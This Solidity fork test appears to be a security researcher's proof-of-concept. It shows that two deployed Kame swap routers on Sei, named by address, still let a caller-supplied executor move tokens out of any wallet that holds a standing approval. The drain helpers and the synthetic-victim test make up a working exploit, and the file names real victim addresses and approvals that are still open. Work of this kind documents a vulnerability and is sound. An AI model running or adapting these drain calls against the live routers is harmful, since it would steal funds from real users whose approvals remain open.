// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

interface Vm {
    function createSelectFork(string calldata urlOrAlias, uint256 blockNumber) external returns (uint256);
    function envString(string calldata name) external view returns (string memory);
    function deal(address who, uint256 newBalance) external;
    function prank(address msgSender) external;
}

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function allowance(address, address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function deposit() external payable;
}

interface IKameV1 {
    struct SwapParams {
        address srcToken;
        address dstToken;
        uint256 amount;
        uint256 minReturnAmount;
        address payable executor;
        bytes executeParams;
        bytes extraDatas;
    }
    function swap(SwapParams calldata params) external payable returns (uint256);
    function owner() external view returns (address);
}

interface IKameV2 {
    struct SwapParams {
        address srcToken;
        address dstToken;
        uint256 amount;
        address payable executor;
        bytes executeParams;
        bytes extraData;
    }
    function swap(SwapParams calldata params) external payable returns (uint256);
    function owner() external view returns (address);
}

/// @title EX-261 fresh-pin fork proof (NO-GO package)
/// 1) Proves all six dossier residual victims are already drained (balances zero).
/// 2) Proves deployed routers v1/v2 still accept caller-supplied executor and drain a
///    synthetic victim with a standing approval (the vulnerability itself is unfixed).
/// Run: SEI_RPC=$RPC_URL forge test -vv --fork-url not-used (test creates fork itself)
contract EX261FreshForkTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    uint256 constant PIN = 251600573;
    address constant ROUTER_V1 = 0x1415E8eeC45DAE07E7bBdf57A88ea0a309233617;
    address constant ROUTER_V2 = 0x14bb98581Ac1F1a43fD148db7d7D793308Dc4d80;
    address constant ARACHNID = 0x4e59b44847b379578588920cA78FbF26c0B4956C;
    address constant WETH = 0x160345fC359604fC6e70E3c5fAcbdE5F7A9342d8;
    address constant YAKA = 0x51121BCAE92E302f19D06C193C95E1f7b81a444b;
    address constant WSEI = 0xE30feDd158A2e3b13e9badaeABaFc5516e95e8C7;
    address constant MILLI = 0x95597EB8D227a7c4B4f5E807a815C5178eE6dBE1;

    address constant V_WETH = 0x8C18A9678db391A7b7471E4132aF515e0feDd2Be;
    address constant V_YAKA = 0x8e4379D9B5E4c7441499272BFe8E7583026151E0;
    address constant V_WSEI_A = 0x54df41b62558C1bC5C33ad222ad008E4564c06a9;
    address constant V_WSEI_B = 0xf15d03D02aC4a5c8944435416587FF3a4c9c5ea1;
    address constant V_MILLI_A = 0x5daBC0e7EEc1D0Cbc19C51ED61fe391062D5F0d1;
    address constant V_MILLI_B = 0x6A250f1edbe4BEa1E43c2793D26D164048482739;

    address attacker = address(0xA77AC4E5);
    address syntheticVictim = address(0x51A7E71C);

    event GasUsed(string name, uint256 gasUsed);

    function setUp() public {
        vm.createSelectFork(vm.envString("SEI_RPC"), PIN);
    }

    function _drainV1(address token, address victim, uint256 amount, address recipient)
        internal
        returns (uint256 gasUsed)
    {
        bytes memory callData = abi.encodeWithSelector(bytes4(keccak256("transferFrom(address,address,uint256)")), victim, recipient, amount);
        IKameV1.SwapParams memory p = IKameV1.SwapParams({
            srcToken: address(0),
            dstToken: address(0),
            amount: 0,
            minReturnAmount: 1,
            executor: payable(token),
            executeParams: callData,
            extraDatas: ""
        });
        uint256 g0 = gasleft();
        uint256 ret = IKameV1(ROUTER_V1).swap(p);
        gasUsed = g0 - gasleft();
        require(ret == 1, "v1 return != 1");
    }

    function _drainV2(address token, address victim, uint256 amount, address recipient)
        internal
        returns (uint256 gasUsed)
    {
        bytes memory callData = abi.encodeWithSelector(bytes4(keccak256("transferFrom(address,address,uint256)")), victim, recipient, amount);
        IKameV2.SwapParams memory p = IKameV2.SwapParams({
            srcToken: address(0),
            dstToken: address(0),
            amount: 0,
            executor: payable(token),
            executeParams: callData,
            extraData: ""
        });
        uint256 g0 = gasleft();
        IKameV2(ROUTER_V2).swap(p);
        gasUsed = g0 - gasleft();
    }

    function test_freshPin_state_allDossierVictimsDrained() public view {
        require(block.number == PIN, "pin mismatch");
        require(ROUTER_V1.code.length == 2111, "v1 code size");
        require(ROUTER_V2.code.length == 2097, "v2 code size");
        require(IKameV1(ROUTER_V1).owner() == ARACHNID, "v1 owner");
        require(IKameV2(ROUTER_V2).owner() == ARACHNID, "v2 owner");
        require(ROUTER_V2.balance == 12395875736223585727, "v2 native locked balance changed");
        // Known WETH/YAKA/WSEI dossier victims now hold 0 tokens (drained at block 251419354).
        // MILLI is checked via live eth_call in evidence/live_state_fresh.json because its balanceOf
        // calls Sei precompile 0x1004 which local Foundry EVM cannot emulate.
        require(IERC20(WETH).balanceOf(V_WETH) == 0, "WETH victim not drained");
        require(IERC20(YAKA).balanceOf(V_YAKA) == 0, "YAKA victim not drained");
        require(IERC20(WSEI).balanceOf(V_WSEI_A) == 0, "WSEI A not drained");
        require(IERC20(WSEI).balanceOf(V_WSEI_B) == 0, "WSEI B not drained");
        // Standing approvals still exist, so the vulnerability remains reachable for future victims.
        require(IERC20(WETH).allowance(V_WETH, ROUTER_V1) > 0, "v1 WETH allowance gone");
        require(IERC20(WSEI).allowance(V_WSEI_B, ROUTER_V1) > 0, "v1 WSEI allowance gone");
    }

    function test_freshPin_syntheticVictim_stillDrainable_v1_v2() public {
        vm.deal(syntheticVictim, 1 ether);
        vm.prank(syntheticVictim);
        IERC20(WSEI).deposit{value: 1 ether}();
        vm.prank(syntheticVictim);
        IERC20(WSEI).approve(ROUTER_V1, type(uint256).max);
        vm.prank(syntheticVictim);
        IERC20(WSEI).approve(ROUTER_V2, type(uint256).max);

        uint256 lockedBefore = ROUTER_V2.balance;
        uint256 g = _drainV1(WSEI, syntheticVictim, 0.4 ether, attacker);
        emit GasUsed("v1 synthetic WSEI", g);
        g = _drainV2(WSEI, syntheticVictim, 0.6 ether, attacker);
        emit GasUsed("v2 synthetic WSEI", g);

        require(IERC20(WSEI).balanceOf(attacker) == 1 ether, "attacker did not receive");
        require(IERC20(WSEI).balanceOf(syntheticVictim) == 0, "victim not drained");
        require(ROUTER_V2.balance == lockedBefore, "router locked native moved");
    }

    function test_freshPin_negativeControl_noAllowanceReverts() public {
        // A victim with zero allowance cannot be drained; router bubbles ExecuteFailed.
        bytes memory callData = abi.encodeWithSelector(bytes4(keccak256("transferFrom(address,address,uint256)")), address(0xBAD), attacker, 1);
        IKameV1.SwapParams memory p = IKameV1.SwapParams({
            srcToken: address(0), dstToken: address(0), amount: 0, minReturnAmount: 1,
            executor: payable(WSEI), executeParams: callData, extraDatas: ""
        });
        (bool ok,) = ROUTER_V1.call(abi.encodeWithSelector(IKameV1.swap.selector, p));
        require(!ok, "negative control unexpectedly succeeded");
    }
}
